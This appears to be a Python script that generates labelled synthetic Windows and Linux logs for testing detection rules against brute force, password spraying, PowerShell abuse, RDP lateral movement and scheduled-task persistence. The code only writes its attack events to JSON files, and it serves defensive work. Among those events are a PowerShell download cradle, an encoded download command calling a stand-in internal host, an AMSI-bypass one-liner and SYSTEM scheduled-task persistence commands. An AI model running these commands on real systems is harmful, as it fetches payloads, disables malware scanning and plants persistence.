"""
Sysmon & Windows Event Log Simulator
Generates realistic logs that trigger detection rules for 5 MITRE ATT&CK techniques.

Attack scenarios:
  T1110.001 - Brute Force (Password Guessing) via multiple failed logons
  T1059.001 - PowerShell execution with encoded commands / download cradles
  T1110.003 - Password Spraying (one password, many accounts)
  T1021.001 - Lateral Movement via RDP
  T1053.005 - Persistence via Scheduled Tasks
"""

import json
import random
import uuid
import os
from datetime import datetime, timedelta

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
OUTPUT_SYSMON = os.path.join(SCRIPT_DIR, "sysmon_events.json")
OUTPUT_WINEVT = os.path.join(SCRIPT_DIR, "windows_security_events.json")
OUTPUT_AUTH = os.path.join(SCRIPT_DIR, "auth_logs.json")

BASE_TIME = datetime(2026, 4, 20, 8, 0, 0)

NORMAL_USERS = ["jsmith", "mwilson", "agarcia", "klee", "tpatel"]
WORKSTATIONS = ["WS-PC01", "WS-PC02", "WS-PC03", "WS-PC04", "WS-PC05"]
SERVERS = ["DC01", "SRV-FILE01", "SRV-WEB01", "SRV-DB01"]
NORMAL_PROCESSES = [
    "C:\\Windows\\System32\\svchost.exe",
    "C:\\Windows\\explorer.exe",
    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
    "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
    "C:\\Windows\\System32\\taskhostw.exe",
    "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
]


def gen_id():
    return str(uuid.uuid4())


def timestamp(offset_minutes=0):
    dt = BASE_TIME + timedelta(minutes=offset_minutes)
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


# ════════════════════════════════════════════════════════════════════
# SYSMON EVENTS
# ════════════════════════════════════════════════════════════════════

def sysmon_process_create(image, cmdline, user, parent, ts, computer="WS-PC01"):
    """Sysmon Event ID 1: Process Creation"""
    return {
        "EventID": 1,
        "EventType": "ProcessCreate",
        "Timestamp": ts,
        "Computer": computer,
        "User": f"YOURLAB\\{user}",
        "Image": image,
        "CommandLine": cmdline,
        "ParentImage": parent,
        "ParentCommandLine": "",
        "ProcessId": random.randint(1000, 65000),
        "ParentProcessId": random.randint(500, 5000),
        "Hashes": f"SHA256={uuid.uuid4().hex}{uuid.uuid4().hex[:32]}",
        "IntegrityLevel": "High" if "System32" in image else "Medium",
        "_label": "normal",
        "_technique": None,
    }


def sysmon_network_connect(image, dest_ip, dest_port, user, ts, computer="WS-PC01"):
    """Sysmon Event ID 3: Network Connection"""
    return {
        "EventID": 3,
        "EventType": "NetworkConnect",
        "Timestamp": ts,
        "Computer": computer,
        "User": f"YOURLAB\\{user}",
        "Image": image,
        "DestinationIp": dest_ip,
        "DestinationPort": dest_port,
        "SourceIp": f"192.168.1.{random.randint(10, 50)}",
        "SourcePort": random.randint(49152, 65535),
        "Protocol": "tcp",
        "_label": "normal",
        "_technique": None,
    }


def sysmon_file_create(image, target_file, user, ts, computer="WS-PC01"):
    """Sysmon Event ID 11: File Created"""
    return {
        "EventID": 11,
        "EventType": "FileCreate",
        "Timestamp": ts,
        "Computer": computer,
        "User": f"YOURLAB\\{user}",
        "Image": image,
        "TargetFilename": target_file,
        "_label": "normal",
        "_technique": None,
    }


# ════════════════════════════════════════════════════════════════════
# NORMAL ACTIVITY
# ════════════════════════════════════════════════════════════════════

def generate_normal_sysmon(count=120):
    events = []
    for i in range(count):
        user = random.choice(NORMAL_USERS)
        computer = random.choice(WORKSTATIONS)
        ts = timestamp(random.randint(0, 480))

        # Normal process creation
        proc = random.choice(NORMAL_PROCESSES)
        events.append(sysmon_process_create(
            proc, proc, user, "C:\\Windows\\explorer.exe", ts, computer
        ))

        # Occasional network connection
        if random.random() < 0.3:
            events.append(sysmon_network_connect(
                "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}",
                443, user, ts, computer
            ))
    return events


def generate_normal_winevt(count=100):
    events = []
    for i in range(count):
        user = random.choice(NORMAL_USERS)
        computer = random.choice(WORKSTATIONS)
        ts = timestamp(random.randint(0, 480))

        # Successful logon (Event ID 4624)
        events.append({
            "EventID": 4624,
            "EventType": "LogonSuccess",
            "Timestamp": ts,
            "Computer": computer,
            "TargetUserName": user,
            "TargetDomainName": "YOURLAB",
            "LogonType": random.choice([2, 3, 10]),
            "IpAddress": f"192.168.1.{random.randint(10, 50)}",
            "WorkstationName": computer,
            "LogonProcessName": "User32",
            "_label": "normal",
            "_technique": None,
        })
    return events


# ════════════════════════════════════════════════════════════════════
# ATTACK: T1110.001 - BRUTE FORCE (Password Guessing)
# ════════════════════════════════════════════════════════════════════

def generate_brute_force():
    """20 failed logons against one account in 5 minutes, then success."""
    events = []
    target_user = "admin"
    attacker_ip = "10.0.0.99"
    base_min = 120  # 2 hours into the day

    # 20 failed attempts (Event ID 4625)
    for i in range(20):
        events.append({
            "EventID": 4625,
            "EventType": "LogonFailure",
            "Timestamp": timestamp(base_min + i * 0.25),
            "Computer": "DC01",
            "TargetUserName": target_user,
            "TargetDomainName": "YOURLAB",
            "LogonType": 3,
            "IpAddress": attacker_ip,
            "WorkstationName": "UNKNOWN",
            "FailureReason": "Unknown user name or bad password",
            "Status": "0xC000006D",
            "SubStatus": "0xC000006A",
            "_label": "malicious",
            "_technique": "T1110.001",
        })

    # Successful logon after brute force
    events.append({
        "EventID": 4624,
        "EventType": "LogonSuccess",
        "Timestamp": timestamp(base_min + 6),
        "Computer": "DC01",
        "TargetUserName": target_user,
        "TargetDomainName": "YOURLAB",
        "LogonType": 3,
        "IpAddress": attacker_ip,
        "WorkstationName": "UNKNOWN",
        "LogonProcessName": "NtLmSsp",
        "_label": "malicious",
        "_technique": "T1110.001",
    })

    return events


# ════════════════════════════════════════════════════════════════════
# ATTACK: T1059.001 - PowerShell Execution
# ════════════════════════════════════════════════════════════════════

def generate_powershell_attacks():
    """Encoded commands, download cradles, AMSI bypass attempts."""
    events = []
    base_min = 180
    attacker = "jsmith"  # compromised account

    # Encoded command execution
    encoded_cmd = "SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAyADAAMAAvAHAAYQB5AGwAbwBhAGQALgBlAHgAZQAgAC0ATwB1AHQARgBpAGwAZQAgAEMAOgBcAFQAZQBtAHAAXABwAGEAeQBsAG8AYQBkAC4AZQB4AGUA"

    events.append(sysmon_process_create(
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        f"powershell.exe -EncodedCommand {encoded_cmd}",
        attacker,
        "C:\\Windows\\System32\\cmd.exe",
        timestamp(base_min),
    ))
    events[-1]["_label"] = "malicious"
    events[-1]["_technique"] = "T1059.001"

    # Download cradle
    events.append(sysmon_process_create(
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        'powershell.exe -NoP -NonI -W Hidden IEX (New-Object Net.WebClient).DownloadString("http://192.168.1.200/payload.ps1")',
        attacker,
        "C:\\Windows\\System32\\cmd.exe",
        timestamp(base_min + 2),
    ))
    events[-1]["_label"] = "malicious"
    events[-1]["_technique"] = "T1059.001"

    # AMSI bypass attempt
    events.append(sysmon_process_create(
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        'powershell.exe [Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiInitFailed","NonPublic,Static").SetValue($null,$true)',
        attacker,
        "C:\\Windows\\explorer.exe",
        timestamp(base_min + 5),
    ))
    events[-1]["_label"] = "malicious"
    events[-1]["_technique"] = "T1059.001"

    # Network callback from PowerShell
    events.append(sysmon_network_connect(
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "192.168.1.200", 80, attacker, timestamp(base_min + 2),
    ))
    events[-1]["_label"] = "malicious"
    events[-1]["_technique"] = "T1059.001"

    # Dropped file
    events.append(sysmon_file_create(
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "C:\\Temp\\payload.exe",
        attacker, timestamp(base_min + 3),
    ))
    events[-1]["_label"] = "malicious"
    events[-1]["_technique"] = "T1059.001"

    return events


# ════════════════════════════════════════════════════════════════════
# ATTACK: T1110.003 - Password Spraying
# ════════════════════════════════════════════════════════════════════

def generate_password_spray():
    """One password tried against many accounts from one source."""
    events = []
    attacker_ip = "10.0.0.88"
    base_min = 240
    targets = ["admin", "jsmith", "mwilson", "agarcia", "klee",
               "tpatel", "svc_backup", "svc_sql", "helpdesk", "ceo"]

    for i, user in enumerate(targets):
        events.append({
            "EventID": 4625,
            "EventType": "LogonFailure",
            "Timestamp": timestamp(base_min + i * 0.5),
            "Computer": "DC01",
            "TargetUserName": user,
            "TargetDomainName": "YOURLAB",
            "LogonType": 3,
            "IpAddress": attacker_ip,
            "WorkstationName": "UNKNOWN",
            "FailureReason": "Unknown user name or bad password",
            "Status": "0xC000006D",
            "SubStatus": "0xC000006A",
            "_label": "malicious",
            "_technique": "T1110.003",
        })

    # One success (weak service account password)
    events.append({
        "EventID": 4624,
        "EventType": "LogonSuccess",
        "Timestamp": timestamp(base_min + 6),
        "Computer": "DC01",
        "TargetUserName": "svc_backup",
        "TargetDomainName": "YOURLAB",
        "LogonType": 3,
        "IpAddress": attacker_ip,
        "WorkstationName": "UNKNOWN",
        "LogonProcessName": "NtLmSsp",
        "_label": "malicious",
        "_technique": "T1110.003",
    })

    return events


# ════════════════════════════════════════════════════════════════════
# ATTACK: T1021.001 - Lateral Movement via RDP
# ════════════════════════════════════════════════════════════════════

def generate_rdp_lateral_movement():
    """Compromised account RDPs to multiple internal servers."""
    events = []
    attacker = "svc_backup"  # compromised from password spray
    attacker_ip = "192.168.1.15"
    base_min = 270

    targets = [
        ("SRV-FILE01", "192.168.1.101"),
        ("SRV-WEB01", "192.168.1.102"),
        ("SRV-DB01", "192.168.1.103"),
    ]

    for i, (server, server_ip) in enumerate(targets):
        # RDP connection (Logon Type 10)
        events.append({
            "EventID": 4624,
            "EventType": "LogonSuccess",
            "Timestamp": timestamp(base_min + i * 8),
            "Computer": server,
            "TargetUserName": attacker,
            "TargetDomainName": "YOURLAB",
            "LogonType": 10,
            "IpAddress": attacker_ip,
            "WorkstationName": "WS-PC03",
            "LogonProcessName": "User32",
            "_label": "malicious",
            "_technique": "T1021.001",
        })

        # Sysmon network event for RDP
        events.append(sysmon_network_connect(
            "C:\\Windows\\System32\\mstsc.exe",
            server_ip, 3389, attacker, timestamp(base_min + i * 8), "WS-PC03",
        ))
        events[-1]["_label"] = "malicious"
        events[-1]["_technique"] = "T1021.001"

    return events


# ════════════════════════════════════════════════════════════════════
# ATTACK: T1053.005 - Scheduled Task Persistence
# ════════════════════════════════════════════════════════════════════

def generate_scheduled_task_persistence():
    """Attacker creates scheduled tasks for persistence."""
    events = []
    attacker = "svc_backup"
    base_min = 310

    # schtasks.exe process creation
    events.append(sysmon_process_create(
        "C:\\Windows\\System32\\schtasks.exe",
        'schtasks.exe /Create /SC DAILY /TN "WindowsUpdate" /TR "C:\\Temp\\payload.exe" /ST 03:00 /RU SYSTEM',
        attacker,
        "C:\\Windows\\System32\\cmd.exe",
        timestamp(base_min),
        "SRV-FILE01",
    ))
    events[-1]["_label"] = "malicious"
    events[-1]["_technique"] = "T1053.005"

    # Windows Event 4698: Scheduled task created
    events.append({
        "EventID": 4698,
        "EventType": "ScheduledTaskCreated",
        "Timestamp": timestamp(base_min),
        "Computer": "SRV-FILE01",
        "SubjectUserName": attacker,
        "SubjectDomainName": "YOURLAB",
        "TaskName": "\\WindowsUpdate",
        "TaskContent": {
            "Actions": {"Exec": {"Command": "C:\\Temp\\payload.exe"}},
            "Triggers": {"CalendarTrigger": {"StartBoundary": "2026-04-21T03:00:00"}},
            "Principals": {"Principal": {"UserId": "S-1-5-18", "RunLevel": "HighestAvailable"}},
        },
        "_label": "malicious",
        "_technique": "T1053.005",
    })

    # Second task with PowerShell reverse shell
    events.append(sysmon_process_create(
        "C:\\Windows\\System32\\schtasks.exe",
        'schtasks.exe /Create /SC ONLOGON /TN "SystemHealthCheck" /TR "powershell.exe -EncodedCommand JABjAGwAaQBlAG4A..." /RU SYSTEM',
        attacker,
        "C:\\Windows\\System32\\cmd.exe",
        timestamp(base_min + 3),
        "SRV-WEB01",
    ))
    events[-1]["_label"] = "malicious"
    events[-1]["_technique"] = "T1053.005"

    events.append({
        "EventID": 4698,
        "EventType": "ScheduledTaskCreated",
        "Timestamp": timestamp(base_min + 3),
        "Computer": "SRV-WEB01",
        "SubjectUserName": attacker,
        "SubjectDomainName": "YOURLAB",
        "TaskName": "\\SystemHealthCheck",
        "TaskContent": {
            "Actions": {"Exec": {"Command": "powershell.exe", "Arguments": "-EncodedCommand JABjAGwAaQBlAG4A..."}},
            "Triggers": {"LogonTrigger": {}},
            "Principals": {"Principal": {"UserId": "S-1-5-18", "RunLevel": "HighestAvailable"}},
        },
        "_label": "malicious",
        "_technique": "T1053.005",
    })

    return events


# ════════════════════════════════════════════════════════════════════
# GENERATE AUTH LOGS (Linux-style for Sentinel)
# ════════════════════════════════════════════════════════════════════

def generate_auth_logs():
    """Linux auth logs: SSH brute force + normal activity."""
    events = []

    # Normal SSH logins
    for i in range(30):
        user = random.choice(["ubuntu", "deploy", "admin"])
        events.append({
            "timestamp": timestamp(random.randint(0, 480)),
            "hostname": random.choice(["web-srv-01", "app-srv-01"]),
            "service": "sshd",
            "message": f"Accepted publickey for {user} from 10.0.1.{random.randint(10,50)} port {random.randint(49152,65535)} ssh2",
            "user": user,
            "source_ip": f"10.0.1.{random.randint(10,50)}",
            "action": "accepted",
            "_label": "normal",
            "_technique": None,
        })

    # SSH brute force
    attacker_ip = "45.33.32.156"
    for i in range(25):
        events.append({
            "timestamp": timestamp(300 + i * 0.2),
            "hostname": "web-srv-01",
            "service": "sshd",
            "message": f"Failed password for root from {attacker_ip} port {random.randint(49152,65535)} ssh2",
            "user": "root",
            "source_ip": attacker_ip,
            "action": "failed",
            "_label": "malicious",
            "_technique": "T1110.001",
        })

    return events


# ════════════════════════════════════════════════════════════════════
# MAIN
# ════════════════════════════════════════════════════════════════════

def main():
    # Sysmon events
    sysmon = generate_normal_sysmon(120)
    sysmon += generate_powershell_attacks()
    sysmon += generate_scheduled_task_persistence()

    # Add RDP network events to sysmon
    rdp_events = generate_rdp_lateral_movement()
    for e in rdp_events:
        if "EventID" in e and e.get("EventID") in (1, 3, 11):
            sysmon.append(e)

    sysmon.sort(key=lambda e: e["Timestamp"])

    # Windows Security events
    winevt = generate_normal_winevt(100)
    winevt += generate_brute_force()
    winevt += generate_password_spray()
    winevt += [e for e in rdp_events if e.get("EventID") in (4624, 4625, 4698)]
    winevt += [e for e in generate_scheduled_task_persistence() if e.get("EventID") == 4698]
    winevt.sort(key=lambda e: e["Timestamp"])

    # Auth logs
    auth = generate_auth_logs()
    auth.sort(key=lambda e: e["timestamp"])

    # Write files
    with open(OUTPUT_SYSMON, "w") as f:
        json.dump({"events": sysmon}, f, indent=2)

    with open(OUTPUT_WINEVT, "w") as f:
        json.dump({"events": winevt}, f, indent=2)

    with open(OUTPUT_AUTH, "w") as f:
        json.dump({"events": auth}, f, indent=2)

    # Stats
    def count_labels(evts):
        m = sum(1 for e in evts if e.get("_label") == "malicious")
        return len(evts), m

    s_total, s_mal = count_labels(sysmon)
    w_total, w_mal = count_labels(winevt)
    a_total, a_mal = count_labels(auth)

    print("Sample logs generated:")
    print(f"  Sysmon events:            {s_total} ({s_mal} malicious) -> {OUTPUT_SYSMON}")
    print(f"  Windows Security events:  {w_total} ({w_mal} malicious) -> {OUTPUT_WINEVT}")
    print(f"  Auth logs:                {a_total} ({a_mal} malicious) -> {OUTPUT_AUTH}")
    print(f"\n  MITRE ATT&CK techniques covered:")
    print(f"    T1110.001 - Brute Force (Password Guessing)")
    print(f"    T1059.001 - PowerShell Execution")
    print(f"    T1110.003 - Password Spraying")
    print(f"    T1021.001 - Lateral Movement via RDP")
    print(f"    T1053.005 - Scheduled Task Persistence")


if __name__ == "__main__":
    main()
